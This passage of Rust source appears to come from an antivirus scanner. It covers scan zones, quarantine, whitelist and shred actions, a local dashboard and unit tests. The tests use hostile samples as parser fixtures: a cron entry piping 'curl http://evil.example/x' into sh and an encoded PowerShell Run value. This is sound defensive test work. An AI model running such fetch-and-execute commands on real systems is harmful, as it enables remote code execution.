            .or_else(|| std::env::var_os("TMP"))
            .map(PathBuf::from)
            .unwrap_or_else(|| PathBuf::from(r"C:\Windows\Temp"));
        zones.push(temp);
        if let Some(local) = std::env::var_os("LOCALAPPDATA").map(PathBuf::from) {
            zones.push(local.join("Programs"));
            zones.push(local); // bounded depth via index walk? full walk bounded by cap
        }
    }
    #[cfg(not(windows))]
    {
        if let Some(home) = std::env::var_os("HOME").map(PathBuf::from) {
            zones.push(home.join("Downloads"));
            zones.push(home.join("Desktop"));
            zones.push(home.join(".local/bin"));
        }
        zones.push(
            std::env::var_os("TMPDIR")
                .map(PathBuf::from)
                .unwrap_or_else(|| PathBuf::from("/tmp")),
        );
    }
    zones
}

// ---------------------------------------------------------------------------
// Context-menu scan: Cyber-HUD notification + dashboard deep X-Ray view
// ---------------------------------------------------------------------------

/// Show the Cyber-HUD card for `report` and drain button presses for a
/// bounded window (the Windows popup holds until dismiss/timeout).
pub fn notify_and_wait(report: &ScanReport, path: &Path, wait_ms: u64) -> Vec<PendingAction> {
    let path_s = path.display().to_string();
    let spec = custom_notify::CardSpec::for_verdict(
        report.verdict,
        &path_s,
        &report.exact_cause_summary,
        Some(report.scan_duration_microseconds),
        &path_s,
    );
    let hold = spec.hold_ms.min(wait_ms);
    let _ = custom_notify::show(spec);
    // Only the Win32 popup has clickable buttons; the console renderer
    // cannot produce actions, so don't stall CLI runs on Unix.
    #[cfg(not(windows))]
    {
        let _ = hold;
        Vec::new()
    }
    #[cfg(windows)]
    {
        let mut actions = Vec::new();
        let steps = (hold / 100).max(1);
        for _ in 0..steps {
            std::thread::sleep(Duration::from_millis(100));
            actions.extend(custom_notify::take_pending_actions());
            if !actions.is_empty() {
                break;
            }
        }
        actions
    }
}

/// Apply drained card button presses (quarantine / whitelist / shred).
pub fn apply_actions(actions: &[PendingAction], report: &ScanReport, path: &Path) {
    for a in actions {
        match a.action {
            custom_notify::CardAction::Quarantine => match zray_vault::isolate_file(path, report) {
                Ok(id) => println!("  quarantined → vault id {id}"),
                Err(e) => eprintln!("  quarantine failed: {e}"),
            },
            custom_notify::CardAction::AllowWhitelist
            | custom_notify::CardAction::TrustOptimizer
            | custom_notify::CardAction::RestoreAllow => {
                if path.is_file() {
                    match zray_cache::partial_hash_file(path) {
                        Ok(partial) => {
                            let mut cache = zray_cache::lock_global();
                            cache.whitelist_restored(
                                &partial,
                                &report.blake3_hash,
                                report.file_size,
                            );
                            let _ = cache.flush_if_dirty();
                            println!("  whitelisted — future scans skip this file");
                        }
                        Err(e) => eprintln!("  whitelist failed: {e}"),
                    }
                }
                // Phase 5: bridge the trusted file into Windows Security.
                if let Ok(entry) =
                    zray_realtime::wsc::sync_trust_path(&path.display().to_string(), "trust")
                {
                    match entry.error {
                        None => println!("  synced → Windows Security exclusions ({})", entry.path),
                        Some(err) => eprintln!("  Windows Security sync failed: {err}"),
                    }
                }
            }
            custom_notify::CardAction::Shred => match shred_file(path) {
                Ok(()) => println!("  shredded — file overwritten and removed"),
                Err(e) => eprintln!("  shred failed: {e}"),
            },
            custom_notify::CardAction::AllowInstall => {
                if let Ok(id) = a.context.parse::<u64>() {
                    match zray_realtime::registry_sentry::allow_installer(id) {
                        Ok(d) => println!("  {d}"),
                        Err(e) => eprintln!("  allow failed: {e}"),
                    }
                }
            }
            custom_notify::CardAction::UndoInstallerChanges => {
                if let Ok(id) = a.context.parse::<u64>() {
                    match zray_realtime::registry_sentry::undo_session(id) {
                        Ok(d) => println!("  {d}"),
                        Err(e) => eprintln!("  undo failed: {e}"),
                    }
                }
            }
            custom_notify::CardAction::AbortInstaller => {
                if let Ok(id) = a.context.parse::<u64>() {
                    match zray_realtime::registry_sentry::abort_installer(id) {
                        Ok(d) => println!("  {d}"),
                        Err(e) => eprintln!("  abort failed: {e}"),
                    }
                }
            }
            custom_notify::CardAction::UndoRegistryKey => {
                if let Ok(id) = a.context.parse::<u64>() {
                    match zray_realtime::registry_sentry::revert(id) {
                        Ok(d) => println!("  {d}"),
                        Err(e) => eprintln!("  undo failed: {e}"),
                    }
                }
            }
            custom_notify::CardAction::Quarantined | custom_notify::CardAction::OpenFull => {}
        }
    }
}

/// Overwrite a file with zeros, flush, and remove it.
pub fn shred_file(path: &Path) -> std::io::Result<()> {
    use std::io::{Read, Seek, SeekFrom, Write};
    let len = std::fs::metadata(path)?.len();
    let mut f = std::fs::OpenOptions::new().write(true).open(path)?;
    let chunk = vec![0u8; 64 * 1024];
    let mut remaining = len;
    while remaining > 0 {
        let n = chunk.len().min(remaining as usize);
        f.write_all(&chunk[..n])?;
        remaining -= n as u64;
    }
    f.flush()?;
    f.seek(SeekFrom::Start(0))?;
    // Second pass verify (best effort).
    let mut probe = vec![0u8; 4096.min(len as usize)];
    if len > 0 {
        let _ = f.seek(SeekFrom::Start(0));
        let _ = f.read_exact(&mut probe);
        debug_assert!(probe.iter().all(|&b| b == 0));
    }
    drop(f);
    std::fs::remove_file(path)
}

fn urlencode(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for b in s.bytes() {
        match b {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' | b'/' => {
                out.push(b as char)
            }
            _ => out.push_str(&format!("%{b:02X}")),
        }
    }
    out
}

/// Minimal std-only localhost GET (used to detect a running dashboard).
pub fn http_local_get(port: u16, path: &str) -> Option<String> {
    use std::io::{Read, Write};
    let mut stream = std::net::TcpStream::connect(("127.0.0.1", port)).ok()?;
    stream
        .set_read_timeout(Some(Duration::from_millis(750)))
        .ok()?;
    let req = format!("GET {path} HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nConnection: close\r\n\r\n");
    stream.write_all(req.as_bytes()).ok()?;
    let mut out = String::new();
    let _ = stream.read_to_string(&mut out);
    Some(out)
}

/// Ensure the dashboard is running, then open the deep X-Ray view for `path`.
pub fn open_deep_view(path: &Path, port: u16) {
    let up = || http_local_get(port, "/api/status").is_some_and(|r| r.starts_with("HTTP/1.1 200"));
    if !up() {
        if let Ok(exe) = std::env::current_exe() {
            let mut cmd = std::process::Command::new(exe);
            cmd.arg("gui")
                .arg("--no-open")
                .arg("--port")
                .arg(port.to_string());
            #[cfg(windows)]
            {
                use std::os::windows::process::CommandExt;
                // CREATE_NO_WINDOW — never flash a console for the daemon.
                cmd.creation_flags(0x0800_0000);
            }
            let _ = cmd.spawn();
        }
        for _ in 0..40 {
            if up() {
                break;
            }
            std::thread::sleep(Duration::from_millis(100));
        }
    }
    let url = format!(
        "http://127.0.0.1:{port}/?file={}",
        urlencode(&path.display().to_string())
    );
    crate::gui::open_browser_url(&url);
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn reg_query_parser() {
        let out = "HKEY_CURRENT_USER\\Software\\…\\Run\n    Updater    REG_SZ    C:\\Users\\x\\up.exe --silent\n    Bad       REG_SZ    powershell -enc AAAA\n";
        let vals = parse_reg_query(out);
        assert_eq!(vals.len(), 2);
        assert_eq!(vals[0].0, "Updater");
        assert!(vals[0].1.contains("up.exe"));
        assert!(vals[1].1.contains("powershell"));
    }

    #[test]
    fn cron_parser() {
        assert_eq!(parse_cron_command("# comment"), None);
        assert_eq!(parse_cron_command(""), None);
        assert_eq!(
            parse_cron_command("*/5 * * * * curl http://evil.example/x | sh"),
            Some("curl http://evil.example/x | sh".to_string())
        );
        assert_eq!(
            parse_cron_command("@reboot /usr/local/bin/keepalive"),
            Some("/usr/local/bin/keepalive".to_string())
        );
    }

    #[test]
    fn skip_virtual_paths() {
        assert!(skip_path(Path::new("/proc/self/mem")));
        assert!(skip_path(Path::new("/sys/class/net")));
        assert!(skip_path(Path::new("/dev/sda")));
        assert!(!skip_path(Path::new("/home/user/Downloads/file.zip")));
    }

    #[test]
    fn progress_snapshot_math() {
        let job = ScanJob::new(999, "smart");
        {
            let mut g = job.lock();
            g.files_scanned = 100;
            g.cache_hits = 40;
            g.threats_found = 2;
            g.percent = 55.5;
        }
        let snap = job.snapshot();
        assert_eq!(snap.id, 999);
        assert_eq!(snap.files_scanned, 100);
        assert_eq!(snap.cache_hits, 40);
        assert_eq!(snap.threats_found, 2);
        assert!((snap.percent - 55.5).abs() < f64::EPSILON);
        assert!(snap.running);
        assert!(snap.files_per_sec >= 0.0);
    }

    #[test]
    fn smart_job_runs_end_to_end_offline() {
        // Run the real three-stage pipeline in a temp sandbox (no network).
        // Point TMPDIR at an empty dir so stage 3 stays deterministic/fast.
        // The gate + save/restore keep this global TMPDIR mutation from
        // nesting (or deleting) other tests' temp files mid-flight.
        let _gate = crate::temp_gate::lock();
        let zone = std::env::temp_dir().join(format!("zray-zone-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&zone);
        std::fs::create_dir_all(&zone).unwrap();
        let old_tmpdir = std::env::var_os("TMPDIR");
        std::env::set_var("TMPDIR", &zone);
        let job = Arc::new(ScanJob::new(1001, "smart"));
        job.run_smart();
        match old_tmpdir {
            Some(value) => std::env::set_var("TMPDIR", value),
            None => std::env::remove_var("TMPDIR"),
        }
        let _ = std::fs::remove_dir_all(&zone);
        let outcome = job.lock().outcome.clone().expect("outcome");
        assert_eq!(outcome.mode, "smart");
        assert!(outcome.json["stages"]
            .as_array()
            .is_some_and(|s| s.len() == 3));
        assert!(!job.snapshot().running);
    }

    #[test]
    fn all_scan_job_on_small_tree() {
        let _gate = crate::temp_gate::lock();
        let dir = std::env::temp_dir().join(format!("zray-allscan-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("a.txt"), b"hello clean world").unwrap();
        std::fs::write(dir.join("b.zip"), b"plain notes, no archive structure").unwrap();
        let job = Arc::new(ScanJob::new(1002, "all"));
        job.run_all(dir.clone());
        let outcome = job.lock().outcome.clone().expect("outcome");
        assert_eq!(outcome.mode, "all");
        assert!(
            outcome.files_scanned >= 2,
            "scanned {}",
            outcome.files_scanned
        );
        assert_eq!(outcome.exit_code, 0);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn stalled_job_is_reaped_with_partial_results() {
        // A scan that stops ticking (hung/locked file) must end cleanly with
        // its partial results — never stay "running" forever (the mid-scan
        // freeze the user saw).
        let _gate = crate::temp_gate::lock();
        let job = ScanJob::new(1007, "all");
        {
            let mut g = job.lock();
            g.files_scanned = 3;
        }
        // ZERO threshold: the job's fresh last_tick counts as stalled —
        // no clock subtraction (panics on freshly booted Windows runners).
        job.reap_if_stalled_after(Duration::ZERO);
        let snap = job.snapshot();
        assert!(!snap.running, "stalled job must not stay running");
        assert_eq!(snap.files_scanned, 3, "partial results must be kept");
        assert!(
            snap.findings.iter().any(|f| f.contains("stalled")),
            "stall reason must be visible: {:?}",
            snap.findings
        );
        // Idempotent: reaping / finishing again changes nothing.
        job.reap_if_stalled();
        let out = job.finish(serde_json::json!({}));
        assert_eq!(out.files_scanned, 3);
        assert_eq!(
            out.findings
                .iter()
                .filter(|f| f.contains("stalled"))
                .count(),
            1,
            "stall note must not duplicate"
        );
    }

    #[test]
    fn fresh_job_is_not_reaped() {
        let _gate = crate::temp_gate::lock();
        let job = ScanJob::new(1009, "smart");
        job.reap_if_stalled();
        assert!(job.snapshot().running, "a ticking job must stay running");
    }

    #[test]
    fn unreadable_files_are_summarized_not_sprayed() {
        // One unscannable path → one skip counter; the per-file error never
        // appears as a finding, and finish() reports a single summary line.
        let _gate = crate::temp_gate::lock();
        let job = ScanJob::new(1008, "smart");
        scan_one(&job, Path::new("/zray/definitely/not/a/real/path"));
        assert_eq!(job.lock().skipped, 1, "unreadable file must be counted");
        assert!(
            job.lock().findings.is_empty(),
            "no per-file error spam: {:?}",
            job.lock().findings
        );
        let out = job.finish(serde_json::json!({}));
        assert_eq!(out.files_scanned, 0);
        assert!(
            out.findings
                .iter()
                .any(|f| f.contains("1 file(s) skipped") && f.contains("access denied")),
            "single skip summary expected: {:?}",
            out.findings
        );
    }

    #[test]
    fn detected_threats_are_auto_quarantined() {
        // Detection without action is the bug the user reported: a scan
        // that flags a threat must MOVE it into the vault, live.
        let _gate = crate::temp_gate::lock();
        let vault = std::env::temp_dir().join(format!("zray-qvault-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&vault);
        std::env::set_var("ZRAY_VAULT_DIR", &vault);
        let dir = std::env::temp_dir().join(format!("zray-qscan-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let eicar = dir.join("eicar.com");
        // The industry-standard EICAR test string — must be flagged.
        std::fs::write(
            &eicar,
            b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
        )
        .unwrap();

        let job = ScanJob::new(1011, "all");
        scan_one(&job, &eicar);
        {
            let g = job.lock();
            assert_eq!(
                g.threats_found, 1,
                "EICAR must be detected: {:?}",
                g.findings
            );
            assert_eq!(
                g.quarantined, 1,
                "detected threat must be quarantined: {:?}",
                g.findings
            );
            assert_eq!(g.quarantine_failed, 0);
        }
        assert!(
            !eicar.exists(),
            "threat file must be MOVED into the vault, not left on disk"
        );
        let items = zray_vault::list_quarantined().expect("vault must list");
        assert!(
            items.iter().any(|i| i.original_path == eicar),
            "vault must hold the quarantined file: {items:?}"
        );
        let out = job.finish(serde_json::json!({}));
        assert_eq!(out.quarantined, 1);
        assert!(
            out.findings
                .iter()
                .any(|f| f.contains("quarantine vault automatically")),
            "finish must announce the quarantine: {:?}",
            out.findings
        );

        for it in items {
            let _ = zray_vault::purge_file(&it.quarantine_id);
        }
        let _ = std::fs::remove_dir_all(&dir);
        let _ = std::fs::remove_dir_all(&vault);
        std::env::remove_var("ZRAY_VAULT_DIR");
    }

    #[test]
    fn index_survives_unreadable_dirs() {
        let _gate = crate::temp_gate::lock();
        let root = std::env::temp_dir().join(format!("zray-idx-{}", std::process::id()));
        let locked = root.join("locked");
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&locked).unwrap();
        std::fs::write(root.join("ok.txt"), b"visible").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o000)).unwrap();
        }
        let job = ScanJob::new(1004, "all");
        let files = index_files(&root, &job, "test", MAX_ALL_FILES);
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let _ = std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o700));
        }
        assert!(
            files.iter().any(|p| p.ends_with("ok.txt")),
            "readable files must still be indexed, got {files:?}"
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn cancelled_all_scan_still_finishes() {
        // A cancelled scan must always reach an outcome — never wedge the
        // dashboard in a "running" state (the mid-scan freeze bug).
        let _gate = crate::temp_gate::lock();
        let dir = std::env::temp_dir().join(format!("zray-cancel-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        for i in 0..24 {
            std::fs::write(dir.join(format!("f{i}.txt")), format!("file {i}")).unwrap();
        }
        let job = Arc::new(ScanJob::new(1006, "all"));
        job.cancel.store(true, Ordering::Relaxed);
        job.run_all(dir.clone());
        assert!(!job.snapshot().running, "cancelled scan must finish");
        let outcome = job.lock().outcome.clone().expect("outcome");
        assert!(outcome.cancelled, "outcome must record cancellation");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn crash_wrapper_reports_panic_payload() {
        let boxed: Box<dyn std::any::Any + Send> = Box::new("boom".to_string());
        assert_eq!(panic_message(&*boxed), "boom");
        let boxed2: Box<dyn std::any::Any + Send> = Box::new(String::from("bang"));
        assert_eq!(panic_message(&*boxed2), "bang");
        let boxed3: Box<dyn std::any::Any + Send> = Box::new(42_u32);
        assert_eq!(panic_message(&*boxed3), "unknown panic");
    }

    #[test]
    fn urlencode_path() {
        assert_eq!(urlencode("/home/a b/c.txt"), "/home/a%20b/c.txt");
        assert_eq!(urlencode("plain-file_1.txt"), "plain-file_1.txt");
    }

    #[test]
    fn shred_overwrites_and_removes() {
        let _gate = crate::temp_gate::lock();
        let f = std::env::temp_dir().join(format!("zray-shred-{}.bin", std::process::id()));
        std::fs::write(&f, vec![0xAAu8; 100_000]).unwrap();
        shred_file(&f).unwrap();
        assert!(!f.exists());
    }

    #[test]
    fn outcome_tally_and_exit_codes() {
        let job = ScanJob::new(1003, "smart");
        let clean = ScanReport {
            target_path: None,
            file_size: 1,
            blake3_hash: "0".repeat(64),
            file_format: zray_engine::report::FileFormat::RawBinary,
            verdict: ThreatVerdict::Clean,
            exact_cause_summary: "ok".into(),
            detected_behaviors: vec![],
            matched_profiles: vec![],
            network_indicators: vec![],
            pe_metadata: None,
            script_metadata: None,
            archive_metadata: None,
            scan_duration_microseconds: 1,
            served_from_cache: false,
        };
        job.tally(&clean);
        let mut bad = clean.clone();
        bad.verdict = ThreatVerdict::MaliciousThreat;
        bad.exact_cause_summary = "bad stuff".into();
        job.tally(&bad);
        let out = job.finish(serde_json::json!({}));
        assert_eq!(out.files_scanned, 2);
        assert_eq!(out.threats_found, 1);
        assert_eq!(out.clean_found, 1);
        assert_eq!(out.exit_code, 1);
        assert_eq!(out.findings.len(), 1);
    }
}
